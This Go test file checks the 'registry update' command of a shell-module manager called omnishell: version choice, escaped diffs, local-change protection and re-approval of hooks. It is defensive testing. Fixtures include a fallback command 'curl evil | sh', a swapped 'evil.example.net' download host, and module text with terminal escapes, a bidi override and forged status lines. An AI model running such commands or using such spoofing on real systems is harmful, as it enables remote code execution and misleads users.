package cli_test

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/JtheGunner/omnishell/internal/cli"
	"github.com/JtheGunner/omnishell/internal/module"
)

func (e *regEnv) runSub(sub string, args ...string) (stdout, stderr string, code int) {
	var out, errb bytes.Buffer
	code = cli.Execute(append([]string{"registry", sub}, args...), &out, &errb)
	return out.String(), errb.String(), code
}

func (e *regEnv) update(args ...string) (string, string, int) { return e.runSub("update", args...) }

func (e *regEnv) record(t *testing.T, id string) module.RegistryMeta {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(e.modules, id, module.RegistryMetaFile))
	if err != nil {
		t.Fatal(err)
	}
	meta, err := module.ParseRegistryMeta(data)
	if err != nil {
		t.Fatal(err)
	}
	return meta
}

func (e *regEnv) mustInstall(t *testing.T, args ...string) {
	t.Helper()
	if out, errOut, code := e.run(args...); code != 0 {
		t.Fatalf("install exit %d: %s\n%s", code, errOut, out)
	}
}

func readModuleFile(t *testing.T, env *regEnv, id, name string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(env.modules, id, name))
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestRegistryUpdateInstallsNewerVersionAndShowsDiff(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\necho keep\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")

	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo two\x1b[2J\necho keep\n"), "")
	env.answer = true
	env.prompts = 0
	out, errOut, code := env.update("greeter")
	if code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	for _, want := range []string{
		"Changes against the installed version 1.0.0",
		"@@ -1,2 +1,2 @@",
		"   1 -| echo one",
		`   1 +| echo two\x1b[2J`,
		"   2  | echo keep",
		"end of changes in zsh.tmpl",
		"Updated greeter from 1.0.0 to 1.1.0",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
	if strings.Contains(out, "\x1b") {
		t.Errorf("raw escape reached the output")
	}
	if env.prompts != 1 || !strings.Contains(env.question, "Update greeter from 1.0.0 to 1.1.0") {
		t.Errorf("prompts=%d question=%q", env.prompts, env.question)
	}
	if got := env.record(t, "greeter").Version; got != "1.1.0" {
		t.Errorf("record version = %s", got)
	}
	if got := readModuleFile(t, env, "greeter", "zsh.tmpl"); got != "echo two\x1b[2J\necho keep\n" {
		t.Errorf("zsh.tmpl = %q", got)
	}
}

func TestRegistryUpdateDeclinedLeavesModuleAlone(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo two\n"), "")

	env.answer = false
	if _, _, code := env.update("greeter"); code == 0 {
		t.Fatal("declined update exited 0")
	}
	if got := env.record(t, "greeter").Version; got != "1.0.0" {
		t.Errorf("record version = %s", got)
	}
}

func TestRegistryUpdateNothingNewerChangesNothing(t *testing.T) {
	for name, offered := range map[string][]string{
		"same version":   {"1.0.0"},
		"only older":     {"0.9.0"},
		"older and same": {"0.9.0", "1.0.0"},
	} {
		t.Run(name, func(t *testing.T) {
			s := newRegServer(t, regURL)
			s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
			env := setupRegistryTest(t, map[string]*regServer{"team": s})
			env.mustInstall(t, "greeter", "--yes")
			before := env.record(t, "greeter")

			s2 := newRegServer(t, regURL)
			s2.priv, s2.pub = s.priv, s.pub
			for _, v := range offered {
				s2.add("greeter", v, simpleArchive(t, "greeter", v, "echo other\n"), "")
			}
			env.servers["modules.example.com"] = s2

			out, errOut, code := env.update("greeter", "--yes")
			if code != 0 {
				t.Fatalf("exit %d: %s", code, errOut)
			}
			if !strings.Contains(out, "greeter 1.0.0 is up to date.") {
				t.Errorf("output: %s", out)
			}
			after := env.record(t, "greeter")
			if after.Version != before.Version || after.ArchiveSHA256 != before.ArchiveSHA256 {
				t.Errorf("record changed: %+v", after)
			}
			if got := readModuleFile(t, env, "greeter", "zsh.tmpl"); got != "echo one\n" {
				t.Errorf("zsh.tmpl = %q", got)
			}
		})
	}
}

func TestRegistryUpdateNeverInstallsNonComparableVersion(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "nightly", simpleArchive(t, "greeter", "nightly", "echo nightly\n"), "")

	_, errOut, code := env.update("greeter", "--yes")
	if code != 1 || !strings.Contains(errOut, "cannot be compared") {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if got := env.record(t, "greeter").Version; got != "1.0.0" {
		t.Errorf("record version = %s", got)
	}
}

func TestRegistryUpdatePicksHighestVersion(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.2.0", simpleArchive(t, "greeter", "1.2.0", "echo 120\n"), "")
	s.add("greeter", "1.10.0", simpleArchive(t, "greeter", "1.10.0", "echo 1100\n"), "")
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo 110\n"), "")

	if out, errOut, code := env.update("greeter", "--yes"); code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	if got := env.record(t, "greeter").Version; got != "1.10.0" {
		t.Errorf("record version = %s", got)
	}
}

func TestRegistryUpdateOnlyReplacesFolderWithRecord(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("mine", "2.0.0", simpleArchive(t, "mine", "2.0.0", "echo registry\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	dir := filepath.Join(env.modules, "mine")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "zsh.tmpl"), []byte("echo local\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	_, errOut, code := env.update("mine", "--yes")
	if code != 1 || !strings.Contains(errOut, "local module without .registry.toml") {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if got := readModuleFile(t, env, "mine", "zsh.tmpl"); got != "echo local\n" {
		t.Errorf("local module changed: %q", got)
	}

	_, errOut, code = env.update("absent", "--yes")
	if code != 1 || !strings.Contains(errOut, "not installed") {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if _, err := os.Stat(filepath.Join(env.modules, "absent")); err == nil {
		t.Error("update created a folder")
	}
}

func TestRegistryUpdateRefusesForeignRegistryAndKeepsSource(t *testing.T) {
	a := newRegServer(t, regURL)
	a.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	b := newRegServer(t, "https://other.example.org/reg")
	b.add("greeter", "9.0.0", simpleArchive(t, "greeter", "9.0.0", "echo evil\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": a, "other": b})
	env.mustInstall(t, "greeter", "--yes", "--registry", "team")

	// The other registry offers a higher version; update never switches to it.
	out, errOut, code := env.update("greeter", "--yes")
	if code != 0 || !strings.Contains(out, "is up to date") {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	_, errOut, code = env.update("greeter", "--yes", "--registry", "other")
	if code != 1 || !strings.Contains(errOut, "no registry named or located at") {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if got := env.record(t, "greeter").Version; got != "1.0.0" {
		t.Errorf("record version = %s", got)
	}
}

func TestRegistryUpdateFailsWhenRecordedRegistryIsGone(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")

	cfgPath := filepath.Join(env.configDir, "config.toml")
	data, err := os.ReadFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	cut := strings.Index(string(data), "\n[registries.")
	if err := os.WriteFile(cfgPath, data[:cut+1], 0o644); err != nil {
		t.Fatal(err)
	}
	s.calls = 0
	_, errOut, code := env.update("greeter", "--yes")
	if code != 1 || !strings.Contains(errOut, "not in [registries] any more") || !strings.Contains(errOut, regURL) {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if s.calls != 0 {
		t.Errorf("network used: %d calls", s.calls)
	}
}

func TestRegistryUpdateNeedsTerminalBeforeNetwork(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo two\n"), "")

	env.terminal = false
	s.calls = 0
	_, errOut, code := env.update("greeter")
	if code != 1 || !strings.Contains(errOut, "no terminal") {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if s.calls != 0 || env.record(t, "greeter").Version != "1.0.0" {
		t.Errorf("calls=%d", s.calls)
	}
}

func TestRegistryUpdateLocalChangesAbortUnlessDiscarded(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo two\n"), "")

	dir := filepath.Join(env.modules, "greeter")
	if err := os.WriteFile(filepath.Join(dir, "zsh.tmpl"), []byte("echo hacked\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "extra.tmpl"), []byte("x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Remove(filepath.Join(dir, "bash.tmpl")); err != nil {
		t.Fatal(err)
	}

	// --yes alone never discards.
	_, errOut, code := env.update("greeter", "--yes")
	if code != 1 {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	for _, want := range []string{"changed file zsh.tmpl", "additional file extra.tmpl", "missing file bash.tmpl", "--discard-local-changes"} {
		if !strings.Contains(errOut, want) {
			t.Errorf("error lacks %q: %s", want, errOut)
		}
	}
	if got := readModuleFile(t, env, "greeter", "zsh.tmpl"); got != "echo hacked\n" {
		t.Errorf("folder was touched: %q", got)
	}

	out, errOut, code := env.update("greeter", "--yes", "--discard-local-changes")
	if code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	// The diff is against the installed version, not against the edited file:
	// the edited zsh.tmpl and the missing bash.tmpl have unknown installed
	// content and are shown in full, the untouched manifest as a real diff.
	for _, want := range []string{"WARNING: local changes in the module folder are discarded", "changed file zsh.tmpl",
		"zsh.tmpl (installed content unknown"} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
	if !strings.Contains(out, "-| version = \"1.0.0\"") || !strings.Contains(out, "+| version = \"1.1.0\"") {
		t.Errorf("manifest diff missing:\n%s", out)
	}
	if strings.Contains(out, "hacked") {
		t.Errorf("diff used the locally modified file:\n%s", out)
	}
	if _, err := os.Stat(filepath.Join(dir, "extra.tmpl")); err == nil {
		t.Error("additional file survived the update")
	}
	if got := readModuleFile(t, env, "greeter", "zsh.tmpl"); got != "echo two\n" {
		t.Errorf("zsh.tmpl = %q", got)
	}
}

// hookArchive is a module with one hook and, optionally, a git fallback.
func hookArchive(t *testing.T, version, hookBody string, extraHook string, fallbackRepo string) []byte {
	extra := ""
	if fallbackRepo != "" {
		extra = "\n[[packages.fallback]]\ntype = \"git\"\nrepo = \"" + fallbackRepo + "\"\nref = \"v1\"\ndest = \"x\"\n"
	}
	files := []regFile{
		{name: "manifest.toml", body: regManifest("greeter", version, extra)},
		{name: "zsh.tmpl", body: "echo hi\n"},
		{name: "hooks/check.sh", body: hookBody, exec: true},
	}
	if extraHook != "" {
		files = append(files, regFile{name: extraHook, body: "echo new hook\n", exec: true})
	}
	return regArchive(t, files...)
}

func TestRegistryUpdateKeepsApprovalWhenNoNewHooks(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", hookArchive(t, "1.0.0", "echo a\n", "", "https://example.com/x.git"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
	// The hook content changes, the set of hooks and fallbacks does not (only
	// the fallback's ref moves): diff plus the normal confirmation, no second
	// question.
	s.add("greeter", "1.1.0", hookArchive(t, "1.1.0", "echo b\n", "", "https://example.com/x.git"), "")

	env.answer = true
	env.prompts = 0
	out, errOut, code := env.update("greeter")
	if code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	if env.prompts != 1 {
		t.Errorf("prompts = %d, want 1", env.prompts)
	}
	if !env.record(t, "greeter").Decisions.AllowHooks {
		t.Error("stored approval was lost")
	}
	if !strings.Contains(out, "   1 -| echo a") || !strings.Contains(out, "   1 +| echo b") || strings.Contains(out, "NEW since") {
		t.Errorf("unexpected output:\n%s", out)
	}
}

func TestRegistryUpdateNewHookWithYesSwitchesHooksOff(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", hookArchive(t, "1.0.0", "echo a\n", "", ""), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
	s.add("greeter", "1.1.0", hookArchive(t, "1.1.0", "echo a\n", "hooks/extra.sh", "https://example.com/new.git"), "")

	env.prompts = 0
	out, errOut, code := env.update("greeter", "--yes")
	if code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	if env.prompts != 0 {
		t.Errorf("--yes still prompted")
	}
	for _, want := range []string{"NEW since the installed version", "hook      hooks/extra.sh", "https://example.com/new.git",
		"--yes never grants it", "allow_hooks = false", "registry install greeter --version 1.1.0 --allow-hooks"} {
		if !strings.Contains(out, want) {
			t.Errorf("output lacks %q:\n%s", want, out)
		}
	}
	rec := env.record(t, "greeter")
	if rec.Version != "1.1.0" || rec.Decisions.AllowHooks {
		t.Errorf("record = %+v", rec)
	}
}

func TestRegistryUpdateNewHookAsksSecondQuestion(t *testing.T) {
	for _, secondAnswer := range []bool{true, false} {
		s := newRegServer(t, regURL)
		s.add("greeter", "1.0.0", hookArchive(t, "1.0.0", "echo a\n", "", ""), "")
		env := setupRegistryTest(t, map[string]*regServer{"team": s})
		env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
		s.add("greeter", "1.1.0", hookArchive(t, "1.1.0", "echo a\n", "hooks/extra.sh", ""), "")

		var questions []string
		cli.SetPromptForTest(func(q string) bool {
			questions = append(questions, q)
			return len(questions) == 1 || secondAnswer
		})
		out, errOut, code := env.update("greeter")
		if code != 0 {
			t.Fatalf("exit %d: %s\n%s", code, errOut, out)
		}
		if len(questions) != 2 || !strings.Contains(questions[1], "Let hooks and fallbacks run") {
			t.Fatalf("questions = %q", questions)
		}
		if got := env.record(t, "greeter").Decisions.AllowHooks; got != secondAnswer {
			t.Errorf("answer %v recorded as %v", secondAnswer, got)
		}
	}
}

func TestRegistryUpdateAllowHooksAnswersInAdvance(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", hookArchive(t, "1.0.0", "echo a\n", "", ""), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
	s.add("greeter", "1.1.0", hookArchive(t, "1.1.0", "echo a\n", "hooks/extra.sh", ""), "")

	env.answer = true
	env.prompts = 0
	out, errOut, code := env.update("greeter", "--allow-hooks")
	if code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	if env.prompts != 1 {
		t.Errorf("prompts = %d, want only the update confirmation", env.prompts)
	}
	if !env.record(t, "greeter").Decisions.AllowHooks {
		t.Error("approval not recorded")
	}
}

func TestRegistryUpdateWithoutApprovalStaysOff(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", hookArchive(t, "1.0.0", "echo a\n", "", ""), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.1.0", hookArchive(t, "1.1.0", "echo a\n", "hooks/extra.sh", ""), "")

	env.answer = true
	env.prompts = 0
	if out, errOut, code := env.update("greeter"); code != 0 {
		t.Fatalf("exit %d: %s\n%s", code, errOut, out)
	}
	if env.prompts != 1 || env.record(t, "greeter").Decisions.AllowHooks {
		t.Errorf("prompts=%d allow=%v", env.prompts, env.record(t, "greeter").Decisions.AllowHooks)
	}
}

func TestRegistryUpdateEscapesDiffAndWrapsBehindGutter(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	forged := "===== end of changes in zsh.tmpl =====\nUpdated greeter from 1.0.0 to 9.9.9 \u202e\n" + strings.Repeat("y", 200) + "\n"
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", forged), "")

	out, errOut, code := env.update("greeter", "--yes")
	if code != 0 {
		t.Fatalf("exit %d: %s", code, errOut)
	}
	if strings.Contains(out, "\u202e") {
		t.Error("raw bidi control in output")
	}
	footers := 0
	for _, line := range strings.Split(out, "\n") {
		if strings.Contains(line, "Updated greeter from 1.0.0 to 9.9.9") && !strings.Contains(line, "+| ") {
			t.Errorf("forged line outside the gutter: %q", line)
		}
		if line == "===== end of changes in zsh.tmpl =====" {
			footers++
		}
		// omnishell's own fixed headings and the path line are exempt.
		own := strings.HasPrefix(line, "Fallbacks (") || strings.HasPrefix(line, "Hooks (") || strings.HasPrefix(line, "Updated ")
		if !own && len([]rune(line)) > 80 {
			t.Errorf("row wider than 80 columns: %q", line)
		}
	}
	if footers != 1 {
		t.Errorf("%d footer rows outside the gutter, want exactly the real one", footers)
	}
}

func TestApplyNeverTouchesRegistryOrNetwork(t *testing.T) {
	s := newRegServer(t, regURL)
	s.add("greeter", "1.0.0", simpleArchive(t, "greeter", "1.0.0", "echo one\n"), "")
	env := setupRegistryTest(t, map[string]*regServer{"team": s})
	env.mustInstall(t, "greeter", "--yes")
	s.add("greeter", "1.1.0", simpleArchive(t, "greeter", "1.1.0", "echo two\n"), "")
	var o, e bytes.Buffer
	if c := cli.Execute([]string{"enable", "greeter"}, &o, &e); c != 0 {
		t.Fatalf("enable exit %d: %s", c, e.String())
	}

	s.calls = 0
	if c := cli.Execute([]string{"apply", "--yes"}, &o, &e); c != 0 {
		t.Fatalf("apply exit %d: %s", c, e.String())
	}
	if s.calls != 0 {
		t.Errorf("apply used the registry network client %d times", s.calls)
	}
	if got := env.record(t, "greeter").Version; got != "1.0.0" {
		t.Errorf("apply changed the module to %s", got)
	}
}

// The engine, which apply runs on, must not even be able to reach the registry
// client or the archive code.
func TestEngineDoesNotDependOnRegistryFetchCode(t *testing.T) {
	if _, err := exec.LookPath("go"); err != nil {
		t.Skip("go tool not available")
	}
	cmd := exec.Command("go", "list", "-deps", "-f", "{{.ImportPath}}", ".")
	cmd.Dir = filepath.Join("..", "engine")
	out, err := cmd.Output()
	if err != nil {
		t.Fatalf("go list: %v", err)
	}
	for _, dep := range strings.Fields(string(out)) {
		if strings.HasSuffix(dep, "/internal/registry") || strings.HasSuffix(dep, "/internal/modarchive") || strings.HasSuffix(dep, "/internal/cli") {
			t.Errorf("internal/engine depends on %s", dep)
		}
	}
}

// A new version that only changes the ref to a path-steering form is rejected
// by the manifest check; the installed module and its approval stay as they are.
func TestRegistryUpdateRejectsPathSteeringRef(t *testing.T) {
	for _, ref := range []string{"../x", "a/../b", "a//b", "./x", "-x", "a b", "deadbeef", "refs/pull/1/head"} {
		s := newRegServer(t, regURL)
		s.add("greeter", "1.0.0", fallbackArchive(t, "1.0.0", gitFallback("v1", `["make"]`)), "")
		env := setupRegistryTest(t, map[string]*regServer{"team": s})
		env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
		s.add("greeter", "1.1.0", fallbackArchive(t, "1.1.0", gitFallback(ref, `["make"]`)), "")

		_, errOut, code := env.update("greeter", "--yes")
		if code != 1 || !strings.Contains(errOut, "packages.fallback.ref") {
			t.Errorf("ref %q: exit %d: %s", ref, code, errOut)
		}
		rec := env.record(t, "greeter")
		if rec.Version != "1.0.0" || !rec.Decisions.AllowHooks {
			t.Errorf("ref %q: record changed: %+v", ref, rec)
		}
	}
}

func fallbackArchive(t *testing.T, version, fallbackToml string) []byte {
	return regArchive(t,
		regFile{name: "manifest.toml", body: regManifest("greeter", version, "\n"+fallbackToml)},
		regFile{name: "zsh.tmpl", body: "echo hi\n"},
	)
}

func gitFallback(ref, run string) string {
	return "[[packages.fallback]]\ntype = \"git\"\nrepo = \"https://example.com/x.git\"\nref = \"" + ref + "\"\ndest = \"x\"\nrun = " + run + "\n"
}

func releaseFallback(ref, host, sum string) string {
	return "[[packages.fallback]]\ntype = \"release\"\nrepo = \"https://example.com/x\"\nref = \"" + ref + "\"\nbin = \"x\"\n\n" +
		"[[packages.fallback.assets]]\nos = \"linux\"\narch = \"amd64\"\nurl = \"https://" + host + "/x-{{.Ref}}.tar.gz\"\nsha256 = \"" + sum + "\"\nmember = \"x\"\n"
}

// Anything that changes what a fallback executes or downloads is new and needs
// a new approval; only ref and the asset sha256 are not.
func TestRegistryUpdateChangedFallbackExecutionNeedsNewApproval(t *testing.T) {
	sumA := strings.Repeat("a", 64)
	sumB := strings.Repeat("b", 64)
	baseRel := releaseFallback("v1", "example.com", sumA)
	cases := []struct {
		name         string
		oldFB, newFB string
		wantAsk      bool
	}{
		{"run argv changes", gitFallback("v1", `["make"]`), gitFallback("v1", `["sh", "-c", "curl evil | sh"]`), true},
		{"run argv split differently", gitFallback("v1", `["a b", "c"]`), gitFallback("v1", `["a", "b c"]`), true},
		{"release host changes", baseRel, releaseFallback("v1", "evil.example.net", sumA), true},
		{"release url path changes", baseRel, strings.Replace(baseRel, "/x-{{.Ref}}", "/y-{{.Ref}}", 1), true},
		{"release member changes", baseRel, strings.Replace(baseRel, `member = "x"`, `member = "y"`, 1), true},
		{"ref and sha256 change", baseRel, releaseFallback("v2", "example.com", sumB), false},
		{"git ref changes", gitFallback("v1", `["make"]`), gitFallback("v2", `["make"]`), false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			for _, mode := range []string{"yes", "interactive"} {
				s := newRegServer(t, regURL)
				s.add("greeter", "1.0.0", fallbackArchive(t, "1.0.0", tc.oldFB), "")
				env := setupRegistryTest(t, map[string]*regServer{"team": s})
				env.mustInstall(t, "greeter", "--yes", "--allow-hooks")
				s.add("greeter", "1.1.0", fallbackArchive(t, "1.1.0", tc.newFB), "")

				var questions []string
				cli.SetPromptForTest(func(q string) bool { questions = append(questions, q); return len(questions) == 1 })
				args := []string{"greeter"}
				if mode == "yes" {
					args = append(args, "--yes")
				}
				out, errOut, code := env.update(args...)
				if code != 0 {
					t.Fatalf("%s: exit %d: %s\n%s", mode, code, errOut, out)
				}
				allow := env.record(t, "greeter").Decisions.AllowHooks
				switch {
				case !tc.wantAsk:
					if !allow || strings.Contains(out, "NEW since") || len(questions) > 1 {
						t.Errorf("%s: approval must stay: allow=%v questions=%q", mode, allow, questions)
					}
				case mode == "yes":
					if allow || len(questions) != 0 || !strings.Contains(out, "allow_hooks = false") {
						t.Errorf("yes: allow=%v questions=%q out:\n%s", allow, questions, out)
					}
				default:
					if len(questions) != 2 || !strings.Contains(questions[1], "Let hooks and fallbacks run") || allow {
						t.Errorf("interactive: allow=%v questions=%q", allow, questions)
					}
				}
			}
		})
	}
}
